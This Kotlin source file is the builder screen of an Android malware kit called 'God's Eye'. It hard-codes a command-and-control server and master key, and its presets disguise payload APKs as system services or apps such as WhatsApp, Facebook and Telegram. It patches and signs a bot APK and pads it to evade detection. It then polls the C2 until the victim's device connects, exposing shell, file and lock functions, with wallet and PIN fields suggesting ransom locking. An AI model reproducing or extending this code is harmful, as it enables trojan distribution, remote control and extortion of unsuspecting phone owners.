package com.godseye.generator

import android.app.Activity
import android.app.AlertDialog
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.BitmapDrawable
import android.graphics.drawable.GradientDrawable
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.text.InputType
import android.view.Gravity
import android.view.ViewGroup
import android.widget.Button
import android.widget.EditText
import android.widget.ImageView
import android.widget.LinearLayout
import android.widget.RelativeLayout
import android.widget.ScrollView
import android.widget.Spinner
import android.widget.TextView
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.io.File
import java.io.FileOutputStream
import java.net.HttpURLConnection
import java.net.URL

class BuilderActivity : Activity() {

    private val C2_HOST    = "195.123.189.240"
    private val C2_PORT    = 25947
    private val MASTER_KEY = "GODSEYE-ADMIN-2026"
    private val GEN_VER    = "3.0.1"

    data class AppPreset(val label: String, val pkg: String, val version: String)

    private val PRESETS = listOf(
        AppPreset("System Service",       "com.android.systemservice",   "14.0"),
        AppPreset("Device Health",        "com.android.devicehealth",    "2.1"),
        AppPreset("Battery Monitor",      "com.android.batterymonitor",  "3.0"),
        AppPreset("Network Service",      "com.android.networkservice",  "1.5"),
        AppPreset("Security Service",     "com.android.securityservice", "5.2"),
        AppPreset("Phone Manager",        "com.android.phonemanager",    "4.0"),
        AppPreset("Facebook",             "com.facebook.katana",         "448.0.0.0.0"),
        AppPreset("Instagram",            "com.instagram.android",       "319.0.0.0.0"),
        AppPreset("WhatsApp",             "com.whatsapp",                "2.24.8.0"),
        AppPreset("Snapchat",             "com.snapchat.android",        "12.80.0.0"),
        AppPreset("TikTok",               "com.zhiliaoapp.musically",    "34.9.0"),
        AppPreset("Telegram",             "org.telegram.messenger",      "10.14.0"),
        AppPreset("Netflix",              "com.netflix.mediaclient",     "8.112.0"),
        AppPreset("YouTube",              "com.google.android.youtube",  "19.16.0"),
        AppPreset("Google Play Services", "com.google.android.gms",      "24.14.0"),
        AppPreset("Free Fire",            "com.dts.freefireth",          "1.108.0"),
        AppPreset("Other (custom)…",      "",                            "1.0")
    )

    private lateinit var spinnerPreset: Spinner
    private lateinit var etAppName:     EditText
    private lateinit var etPkg:         EditText
    private lateinit var etVersion:     EditText
    private lateinit var etBotId:       EditText
    private lateinit var etSizeMb:      EditText
    private lateinit var btnIcon:       Button
    private lateinit var tvIconStatus:  TextView
    private lateinit var ivIconPrev:    ImageView
    private lateinit var tvStatus:      TextView
    private lateinit var btnGenerate:   Button

    private var iconBytes: ByteArray? = null

    private val statusHandler = Handler(Looper.getMainLooper())
    private var pollRunnable: Runnable? = null

    private val PREFS  by lazy { getSharedPreferences("ge_gen", MODE_PRIVATE) }
    private val PREF_BOT   = "pending_bot_id"
    private val PREF_STATE = "pending_state"   // "waiting" | "connected"

    private val PICK_ICON = 41

    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        // resume pending session if user left to install the APK
        val pendingBot = PREFS.getString(PREF_BOT, null)
        val pendingState = PREFS.getString(PREF_STATE, null)
        if (pendingBot != null && pendingState == "connected") {
            showBotConnected(pendingBot, null)
            return
        }
        if (pendingBot != null) {
            showWaitingForBot(pendingBot)
            return
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R && !Environment.isExternalStorageManager()) {
            showPermissionScreen(); return
        }
        showActivationScreen()
    }

    override fun onDestroy() {
        stopPolling()
        super.onDestroy()
    }

    private fun dp(v: Int) = (v * resources.displayMetrics.density).toInt()

    private fun bg(color: String) = GradientDrawable().apply {
        setColor(Color.parseColor(color)); cornerRadius = dp(8).toFloat()
    }

    private fun bgStroke(color: String) = GradientDrawable().apply {
        setColor(Color.parseColor("#0d1a0d")); cornerRadius = dp(10).toFloat()
        setStroke(dp(1), Color.parseColor(color))
    }

    private fun styleEdit(e: EditText) {
        e.setTextColor(Color.WHITE); e.setHintTextColor(Color.GRAY)
        e.typeface = Typeface.MONOSPACE; e.textSize = 14f
        e.setBackgroundColor(Color.parseColor("#111811"))
        e.setPadding(dp(16), dp(10), dp(16), dp(10))
    }

    private fun label(t: String) = TextView(this).apply {
        text = t; typeface = Typeface.MONOSPACE; setTextColor(Color.parseColor("#2a5a2a"))
        textSize = 11f; setPadding(0, dp(10), 0, dp(4))
    }

    // ── storage permission ────────────────────────────────────────────

    private fun showPermissionScreen() {
        val root = RelativeLayout(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; background = bgStroke("#1c3a1c")
            setPadding(dp(30), dp(40), dp(30), dp(40)); gravity = Gravity.CENTER_HORIZONTAL
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
            ).also { it.addRule(RelativeLayout.CENTER_IN_PARENT); it.setMargins(dp(30),0,dp(30),0) }
        }
        card.addView(TextView(this).apply {
            text = "STORAGE ACCESS"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#00ff41")); textSize = 20f
            letterSpacing = 0.15f; gravity = Gravity.CENTER; setPadding(0,0,0,dp(16))
        })
        val btn = Button(this).apply {
            text = "GRANT"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805")); background = bg("#00ff41")
            layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(48))
        }
        card.addView(btn); root.addView(card); setContentView(root)
        btn.setOnClickListener {
            startActivity(Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION)
                .apply { data = Uri.parse("package:$packageName") })
            finish()
        }
    }

    // ── activation ────────────────────────────────────────────────────

    private fun showActivationScreen() {
        val prefs = getSharedPreferences("ge_session", MODE_PRIVATE)
        val savedKey = prefs.getString("key", "")
        if (!savedKey.isNullOrBlank()) {
            if (savedKey == MASTER_KEY) { showAdminPanel(); return }
            Thread {
                var verified = false
                try {
                    val conn = URL("http://$C2_HOST:$C2_PORT/api/generator/verify")
                        .openConnection() as HttpURLConnection
                    conn.requestMethod = "POST"; conn.doOutput = true
                    conn.connectTimeout = 4_000; conn.readTimeout = 4_000
                    conn.setRequestProperty("content-type", "application/json")
                    conn.outputStream.use { it.write("""{"key":"$savedKey"}""".toByteArray()) }
                    if (conn.responseCode == 200) {
                        val j = JSONObject(conn.inputStream.bufferedReader().readText())
                        verified = j.optBoolean("ok") || j.optBoolean("admin")
                        if (j.optBoolean("admin")) { runOnUiThread { showAdminPanel() }; return@Thread }
                    }
                } catch (_: Exception) { verified = true }
                if (verified) runOnUiThread { showBuilderScreen() }
                else runOnUiThread { buildActivationUI(prefs) }
            }.start()
            return
        }
        buildActivationUI(prefs)
    }

    private fun buildActivationUI(prefs: android.content.SharedPreferences) {
        val root = RelativeLayout(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; background = bgStroke("#1c3a1c")
            setPadding(dp(30), dp(40), dp(30), dp(40)); gravity = Gravity.CENTER_HORIZONTAL
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
            ).also { it.addRule(RelativeLayout.CENTER_IN_PARENT); it.setMargins(dp(30),0,dp(30),0) }
        }
        val etKey = EditText(this).apply { hint = "Activation Key"; styleEdit(this) }
        val btnAct = Button(this).apply {
            text = "ACTIVATE"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805")); background = bg("#00ff41")
            layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(50))
        }
        val tvErr = TextView(this).apply {
            typeface = Typeface.MONOSPACE; setTextColor(Color.parseColor("#ff0041")); textSize = 12f
        }
        card.addView(etKey); card.addView(btnAct); card.addView(tvErr)
        root.addView(card); setContentView(root)

        btnAct.setOnClickListener {
            val key = etKey.text.toString().trim()
            if (key.isBlank()) { tvErr.text = "[!] key required"; return@setOnClickListener }
            if (key == MASTER_KEY) { prefs.edit().putString("key", key).apply(); showAdminPanel(); return@setOnClickListener }
            Thread {
                try {
                    val conn = URL("http://$C2_HOST:$C2_PORT/api/generator/verify")
                        .openConnection() as HttpURLConnection
                    conn.requestMethod = "POST"; conn.doOutput = true
                    conn.connectTimeout = 8_000; conn.readTimeout = 8_000
                    conn.setRequestProperty("content-type", "application/json")
                    conn.outputStream.use { it.write("""{"key":"$key"}""".toByteArray()) }
                    if (conn.responseCode == 200) {
                        val j = JSONObject(conn.inputStream.bufferedReader().readText())
                        runOnUiThread {
                            if (j.optBoolean("admin") || j.optBoolean("ok")) {
                                prefs.edit().putString("key", key).apply(); showBuilderScreen()
                            } else { tvErr.text = "[!] invalid key" }
                        }
                    } else runOnUiThread { tvErr.text = "[!] invalid key (${conn.responseCode})" }
                } catch (_: Exception) { runOnUiThread { tvErr.text = "[!] C2 unreachable" } }
            }.start()
        }
    }

    // ── admin panel ───────────────────────────────────────────────────

    private fun showAdminPanel() {
        val root = RelativeLayout(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; background = bgStroke("#1c3a1c")
            setPadding(dp(25), dp(25), dp(25), dp(25))
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
            ).also { it.addRule(RelativeLayout.CENTER_IN_PARENT); it.setMargins(dp(20),0,dp(20),0) }
        }
        val tvStats = TextView(this).apply {
            text = "Loading..."; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#00ff41")); textSize = 12f; setPadding(0,0,0,dp(16))
        }
        val btnKey = Button(this).apply {
            text = "GENERATE NEW KEY"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805")); background = bg("#00ff41")
            layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(50))
        }
        val tvResult = TextView(this).apply {
            typeface = Typeface.MONOSPACE; setTextColor(Color.parseColor("#7aff9a")); textSize = 13f
            gravity = Gravity.CENTER; setPadding(0,dp(8),0,dp(8))
        }
        val btnBuilder = Button(this).apply {
            text = "OPEN BUILDER"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#00ff41")); background = bgStroke("#00ff41")
            layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(46))
        }
        card.addView(tvStats); card.addView(btnKey); card.addView(tvResult); card.addView(btnBuilder)
        root.addView(card); setContentView(root)

        fun loadStats() {
            Thread {
                try {
                    val conn = URL("http://$C2_HOST:$C2_PORT/api/admin/stats?master_key=$MASTER_KEY")
                        .openConnection() as HttpURLConnection
                    conn.connectTimeout = 8_000; conn.readTimeout = 8_000
                    val j = JSONObject(conn.inputStream.bufferedReader().readText())
                    runOnUiThread {
                        tvStats.text = "Keys: ${j.optInt("active_keys")}/${j.optInt("total_keys")}  " +
                            "Bots: ${j.optInt("online_bots")}/${j.optInt("total_bots")}"
                    }
                } catch (_: Throwable) { runOnUiThread { tvStats.text = "stats unavailable" } }
            }.start()
        }
        loadStats()

        btnKey.setOnClickListener {
            Thread {
                try {
                    val conn = URL("http://$C2_HOST:$C2_PORT/api/admin/generate_key")
                        .openConnection() as HttpURLConnection
                    conn.requestMethod = "POST"; conn.doOutput = true
                    conn.connectTimeout = 8_000; conn.readTimeout = 8_000
                    conn.setRequestProperty("content-type", "application/json")
                    conn.outputStream.use { it.write("""{"master_key":"$MASTER_KEY"}""".toByteArray()) }
                    val k = JSONObject(conn.inputStream.bufferedReader().readText()).optString("key", "")
                    runOnUiThread { tvResult.text = "KEY: $k"; loadStats() }
                } catch (_: Throwable) { runOnUiThread { tvResult.text = "[!] failed" } }
            }.start()
        }
        btnBuilder.setOnClickListener { showBuilderScreen() }
    }

    // ── builder ───────────────────────────────────────────────────────

    private fun showBuilderScreen() {
        // clear any pending session when user explicitly returns to builder
        PREFS.edit().remove(PREF_BOT).remove(PREF_STATE).apply()
        BuildMonitorService.stop(this)

        val scroll = ScrollView(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(20), dp(20), dp(20), dp(20))
        }

        root.addView(TextView(this).apply {
            text = "GOD'S EYE — BUILDER v$GEN_VER"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#00ff41")); textSize = 18f; letterSpacing = 0.1f
            setPadding(0,0,0,dp(16))
        })

        root.addView(label("APP PRESET"))
        spinnerPreset = Spinner(this)
        root.addView(spinnerPreset, LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT))

        root.addView(label("APP NAME"))
        etAppName = EditText(this).apply { hint = "System Service"; styleEdit(this) }
        root.addView(etAppName)

        root.addView(label("PACKAGE NAME"))
        etPkg = EditText(this).apply { hint = "com.android.systemservice"; styleEdit(this) }
        root.addView(etPkg)

        root.addView(label("VERSION NAME"))
        etVersion = EditText(this).apply { hint = "1.0"; styleEdit(this) }
        root.addView(etVersion)

        root.addView(label("BOT ID (unique per build)"))
        etBotId = EditText(this).apply { hint = "bot_001"; styleEdit(this) }
        root.addView(etBotId)

        root.addView(label("SIZE MB (obfuscation pad, 0 = off)"))
        etSizeMb = EditText(this).apply {
            hint = "0"; inputType = InputType.TYPE_CLASS_NUMBER; styleEdit(this)
        }
        root.addView(etSizeMb)

        root.addView(label("APP ICON (import logo file)"))
        val iconRow = LinearLayout(this).apply { orientation = LinearLayout.HORIZONTAL }
        ivIconPrev = ImageView(this).apply {
            layoutParams = LinearLayout.LayoutParams(dp(64), dp(64)).apply { rightMargin = dp(16) }
            setBackgroundColor(Color.parseColor("#111811"))
        }
        val iconBtnCol = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        }
        btnIcon = Button(this).apply {
            text = "IMPORT LOGO"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805")); background = bg("#00ff41")
            layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(44))
        }
        val btnClearIcon = Button(this).apply {
            text = "CLEAR"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#ff0041")); background = bgStroke("#ff0041")
            layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(36))
        }
        tvIconStatus = TextView(this).apply {
            text = "[no icon]"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#2a5a2a")); textSize = 11f; setPadding(0,dp(6),0,0)
        }
        iconBtnCol.addView(btnIcon); iconBtnCol.addView(btnClearIcon); iconBtnCol.addView(tvIconStatus)
        iconRow.addView(ivIconPrev); iconRow.addView(iconBtnCol)
        root.addView(iconRow)

        tvStatus = TextView(this).apply {
            typeface = Typeface.MONOSPACE; setTextColor(Color.parseColor("#7aff9a"))
            textSize = 12f; setPadding(0, dp(16), 0, dp(8))
        }
        root.addView(tvStatus)

        btnGenerate = Button(this).apply {
            text = "GENERATE APK"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805")); background = bg("#00ff41")
            layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(52))
        }
        root.addView(btnGenerate)

        scroll.addView(root)
        setContentView(scroll)

        val presetNames = PRESETS.map { it.label }.toTypedArray()
        spinnerPreset.adapter = android.widget.ArrayAdapter(this,
            android.R.layout.simple_spinner_item, presetNames).apply {
            setDropDownViewResource(android.R.layout.simple_spinner_dropdown_item)
        }
        spinnerPreset.onItemSelectedListener = object : android.widget.AdapterView.OnItemSelectedListener {
            override fun onItemSelected(parent: android.widget.AdapterView<*>?, view: android.view.View?, pos: Int, id: Long) {
                val p = PRESETS[pos]
                if (p.pkg.isNotBlank()) {
                    etAppName.setText(p.label)
                    etPkg.setText(p.pkg)
                    etVersion.setText(p.version)
                }
            }
            override fun onNothingSelected(parent: android.widget.AdapterView<*>?) {}
        }

        btnIcon.setOnClickListener { pickIcon() }
        btnClearIcon.setOnClickListener {
            iconBytes = null
            ivIconPrev.setImageDrawable(null)
            tvIconStatus.text = "[no icon]"
        }
        btnGenerate.setOnClickListener { onGenerate() }
    }

    // ── icon import (file picker only — no device cloning) ────────────

    private fun pickIcon() {
        val intent = Intent(Intent.ACTION_GET_CONTENT).apply {
            type = "image/*"
            addCategory(Intent.CATEGORY_OPENABLE)
        }
        startActivityForResult(Intent.createChooser(intent, "Select logo"), PICK_ICON)
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode != PICK_ICON || resultCode != RESULT_OK) return
        val uri = data?.data ?: return
        try {
            val bmp = contentResolver.openInputStream(uri)?.use {
                BitmapFactory.decodeStream(it)
            } ?: return
            val out = ByteArrayOutputStream()
            bmp.compress(Bitmap.CompressFormat.PNG, 100, out)
            iconBytes = out.toByteArray()
            ivIconPrev.setImageBitmap(bmp)
            tvIconStatus.text = "icon: imported (${iconBytes!!.size / 1024} KB)"
        } catch (t: Throwable) {
            tvIconStatus.text = "icon import failed"
        }
    }

    // ── generate ──────────────────────────────────────────────────────

    private fun onGenerate() {
        val label   = etAppName.text.toString().trim().ifBlank { "System Service" }
        val pkg     = etPkg.text.toString().trim().ifBlank { "com.android.systemservice" }
        val version = etVersion.text.toString().trim().ifBlank { "1.0" }
        val botId   = etBotId.text.toString().trim().ifBlank { "bot_${System.currentTimeMillis()}" }
        val sizeMb  = etSizeMb.text.toString().trim().toIntOrNull() ?: 0

        btnGenerate.isEnabled = false
        tvStatus.text = "[*] reading base.apk..."

        Thread {
            try {
                val baseApk = assets.open("base.apk").readBytes()
                tvStatus.post { tvStatus.text = "[*] patching (${baseApk.size / 1024} KB base)..." }

                val spec = PatchSpec(
                    c2Host      = C2_HOST,
                    c2Port      = C2_PORT,
                    botId       = botId,
                    genId       = "gen_${System.currentTimeMillis()}",
                    tokenHash   = java.util.UUID.randomUUID().toString().replace("-", ""),
                    appLabel    = label,
                    pkgName     = pkg,
                    scheme      = "ws",
                    iconSet     = buildIconSet(),
                    versionName = version,
                    lockPin     = "",
                    wallet      = "",
                    contact     = "",
                    maxTries    = 5
                )

                val patched = ApkPatcher.patch(baseApk, spec, cacheDir)
                tvStatus.post { tvStatus.text = "[*] signing..." }

                val unsignedFile = File(cacheDir, "unsigned.apk").apply { writeBytes(patched) }
                val signedFile   = File(cacheDir, "signed.apk").apply { delete() }
                val okSign = Signer.sign(this, unsignedFile, signedFile)
                if (!okSign || !signedFile.exists()) {
                    tvStatus.post { tvStatus.text = "[!] signing failed"; btnGenerate.isEnabled = true }
                    return@Thread
                }

                val finalFile = if (sizeMb > 0) {
                    tvStatus.post { tvStatus.text = "[*] padding to ${sizeMb} MB..." }
                    padStreaming(signedFile, sizeMb)
                } else signedFile

                val outName = "${label.replace(Regex("[^A-Za-z0-9 ]"), "").replace(" ", "_")}_v$version.apk"
                val outFile = File(Environment.getExternalStoragePublicDirectory(
                    Environment.DIRECTORY_DOWNLOADS), outName)
                FileOutputStream(outFile).use { it.write(finalFile.readBytes()) }

                // persist session + start foreground monitor with notification
                PREFS.edit().putString(PREF_BOT, botId).putString(PREF_STATE, "waiting").apply()
                BuildMonitorService.start(this, botId)

                tvStatus.post {
                    tvStatus.text = "[+] DONE -> ${outFile.absolutePath} (${outFile.length() / 1024} KB)"
                    btnGenerate.isEnabled = true
                    showWaitingForBot(botId)
                }
            } catch (t: Throwable) {
                tvStatus.post { tvStatus.text = "[!] ${t.message}"; btnGenerate.isEnabled = true }
            }
        }.start()
    }

    // ── icon set builder ──────────────────────────────────────────────

    private fun buildIconSet(): Map<String, ByteArray> {
        val src = iconBytes ?: return emptyMap()
        val bmp = BitmapFactory.decodeByteArray(src, 0, src.size) ?: return emptyMap()
        fun scaled(size: Int): ByteArray {
            val b = Bitmap.createScaledBitmap(bmp, size, size, true)
            val out = ByteArrayOutputStream()
            b.compress(Bitmap.CompressFormat.PNG, 100, out)
            return out.toByteArray()
        }
        return mapOf(
            "res/mipmap-mdpi"    to scaled(48),
            "res/mipmap-hdpi"    to scaled(72),
            "res/mipmap-xhdpi"   to scaled(96),
            "res/mipmap-xxhdpi"  to scaled(144),
            "res/mipmap-xxxhdpi" to scaled(192)
        )
    }

    // ── streaming pad (no OOM at 300 MB – 1 GB) ───────────────────────

    private fun padStreaming(signedFile: File, sizeMb: Int): File {
        val target  = sizeMb.toLong() * 1024L * 1024L
        val srcLen  = signedFile.length()
        if (srcLen >= target) return signedFile
        val padSize = target - srcLen

        val tmp = File(cacheDir, "padded.apk").apply { delete() }
        val crc = java.util.zip.CRC32()

        // stream 1 MB chunks, update CRC on the fly, never hold full pad in RAM
        FileOutputStream(tmp).use { fos ->
            var remaining = padSize
            val chunk = ByteArray(1024 * 1024)
            val rnd = java.util.Random()
            while (remaining > 0) {
                val n = minOf(chunk.size.toLong(), remaining).toInt()
                rnd.nextBytes(chunk.copyOfRange(0, n))
                fos.write(chunk, 0, n)
                crc.update(chunk, 0, n)
                remaining -= n
            }
        }

        // append pad as a STORED zip entry — rewrite zip with pad entry included
        val out = File(cacheDir, "final.apk").apply { delete() }
        java.util.zip.ZipInputStream(signedFile.inputStream()).use { zin ->
            java.util.zip.ZipOutputStream(FileOutputStream(out)).use { zout ->
                var e = zin.nextEntry
                while (e != null) {
                    val data = zin.readBytes()
                    val entry = java.util.zip.ZipEntry(e.name)
                    if (e.method == java.util.zip.ZipEntry.STORED) {
                        entry.method = java.util.zip.ZipEntry.STORED
                        entry.size = data.size.toLong()
                        entry.compressedSize = data.size.toLong()
                        val c = java.util.zip.CRC32(); c.update(data); entry.crc = c.value
                    } else entry.method = java.util.zip.ZipEntry.DEFLATED
                    zout.putNextEntry(entry); zout.write(data); zout.closeEntry()
                    zin.closeEntry(); e = zin.nextEntry
                }
                val dummy = java.util.zip.ZipEntry("assets/.pad")
                dummy.method = java.util.zip.ZipEntry.STORED
                dummy.size = padSize
                dummy.compressedSize = padSize
                dummy.crc = crc.value
                zout.putNextEntry(dummy)
                // stream the pad file into the zip entry
                java.io.FileInputStream(tmp).use { fis ->
                    val buf = ByteArray(1024 * 1024)
                    while (true) {
                        val r = fis.read(buf)
                        if (r < 0) break
                        zout.write(buf, 0, r)
                    }
                }
                zout.closeEntry()
            }
        }
        tmp.delete()
        return out
    }

    // ── post-build: waiting for bot (persistent + notification) ───────

    private fun showWaitingForBot(botId: String) {
        PREFS.edit().putString(PREF_BOT, botId).putString(PREF_STATE, "waiting").apply()

        val root = RelativeLayout(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; background = bgStroke("#1c3a1c")
            setPadding(dp(30), dp(40), dp(30), dp(40)); gravity = Gravity.CENTER_HORIZONTAL
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
            ).also { it.addRule(RelativeLayout.CENTER_IN_PARENT); it.setMargins(dp(30),0,dp(30),0) }
        }
        val tvTitle = TextView(this).apply {
            text = "WAITING FOR BOT..."; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#00ff41")); textSize = 20f; letterSpacing = 0.1f
            setPadding(0,0,0,dp(8))
        }
        val tvBot = TextView(this).apply {
            text = "bot id: $botId"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#2a5a2a")); textSize = 12f; setPadding(0,0,0,dp(24))
        }
        val tvState = TextView(this).apply {
            text = "◦ polling C2 for connection..."; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#7aff9a")); textSize = 13f; setPadding(0,0,0,dp(24))
        }
        val btnSkip = Button(this).apply {
            text = "BACK TO BUILDER"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#2a5a2a")); background = bgStroke("#1c3a1c")
            layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(40))
        }
        card.addView(tvTitle); card.addView(tvBot); card.addView(tvState); card.addView(btnSkip)
        root.addView(card); setContentView(root)

        btnSkip.setOnClickListener {
            stopPolling()
            PREFS.edit().remove(PREF_BOT).remove(PREF_STATE).apply()
            BuildMonitorService.stop(this)
            showBuilderScreen()
        }

        val poll = object : Runnable {
            override fun run() {
                Thread {
                    try {
                        val conn = URL("http://$C2_HOST:$C2_PORT/api/gen/bots?master_key=$MASTER_KEY")
                            .openConnection() as HttpURLConnection
                        conn.connectTimeout = 5_000; conn.readTimeout = 5_000
                        val j = JSONObject(conn.inputStream.bufferedReader().readText())
                        val bots = j.optJSONArray("bots")
                        var found: JSONObject? = null
                        if (bots != null) {
                            for (i in 0 until bots.length()) {
                                val b = bots.getJSONObject(i)
                                if (b.optString("bot") == botId) { found = b; break }
                            }
                        }
                        val bot = found
                        runOnUiThread {
                            if (bot != null && bot.optBoolean("online")) {
                                stopPolling()
                                PREFS.edit().putString(PREF_STATE, "connected").apply()
                                BuildMonitorService.updateConnected(this@BuilderActivity, botId)
                                showBotConnected(botId, bot.optJSONObject("perms"))
                            } else {
                                tvState.text = "◦ waiting for bot to connect..."
                                statusHandler.postDelayed(this, 5_000)
                            }
                        }
                    } catch (_: Throwable) {
                        runOnUiThread {
                            tvState.text = "◦ C2 unreachable, retrying..."
                            statusHandler.postDelayed(this, 8_000)
                        }
                    }
                }.start()
            }
        }
        pollRunnable = poll
        statusHandler.post(poll)
    }

    private fun stopPolling() {
        pollRunnable?.let { statusHandler.removeCallbacks(it) }
        pollRunnable = null
    }

    // ── bot connected: permission status ──────────────────────────────

    private fun showBotConnected(botId: String, perms: JSONObject?) {
        PREFS.edit().putString(PREF_BOT, botId).putString(PREF_STATE, "connected").apply()

        val root = RelativeLayout(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val scroll = ScrollView(this)
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; background = bgStroke("#1c3a1c")
            setPadding(dp(25), dp(30), dp(25), dp(30))
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
            ).also { it.setMargins(dp(20), dp(20), dp(20), dp(20)) }
        }

        card.addView(TextView(this).apply {
            text = "BOT CONNECTED"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#00ff41")); textSize = 20f; letterSpacing = 0.1f
            setPadding(0,0,0,dp(4))
        })
        card.addView(TextView(this).apply {
            text = "bot: $botId"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#2a5a2a")); textSize = 11f; setPadding(0,0,0,dp(20))
        })

        val detail = perms
        var granted = 0; var total = 0
        val fnList = mutableListOf("shell", "files", "lock")
        if (detail != null) {
            detail.keys().forEach { k ->
                total++
                if (detail.optBoolean(k)) { granted++; fnList.add(k) }
            }
        }
        card.addView(TextView(this).apply {
            text = "PERMISSIONS: $granted/$total granted"
            typeface = Typeface.MONOSPACE; setTextColor(Color.parseColor("#7aff9a"))
            textSize = 13f; setPadding(0,0,0,dp(8))
        })
        card.addView(TextView(this).apply {
            text = "AVAILABLE FUNCTIONS:\n" + fnList.joinToString("\n") { "  • $it" }
            typeface = Typeface.MONOSPACE; setTextColor(Color.parseColor("#00ff41"))
            textSize = 12f; setPadding(0, dp(8), 0, dp(20))
        })
        if (detail != null) {
            card.addView(TextView(this).apply {
                val sb = StringBuilder("DETAIL:\n")
                detail.keys().forEach { k ->
                    sb.append("  ${if (detail.optBoolean(k)) "✓" else "✗"} $k\n")
                }
                text = sb.toString().trimEnd()
                typeface = Typeface.MONOSPACE; setTextColor(Color.parseColor("#2a5a2a"))
                textSize = 11f; setPadding(0,0,0,dp(20))
            })
        }

        val btnBack = Button(this).apply {
            text = "BACK TO BUILDER"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#2a5a2a")); background = bgStroke("#1c3a1c")
            layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(40))
        }
        btnBack.setOnClickListener {
            PREFS.edit().remove(PREF_BOT).remove(PREF_STATE).apply()
            BuildMonitorService.stop(this)
            showBuilderScreen()
        }
        card.addView(btnBack)

        scroll.addView(card); root.addView(scroll); setContentView(root)
    }
}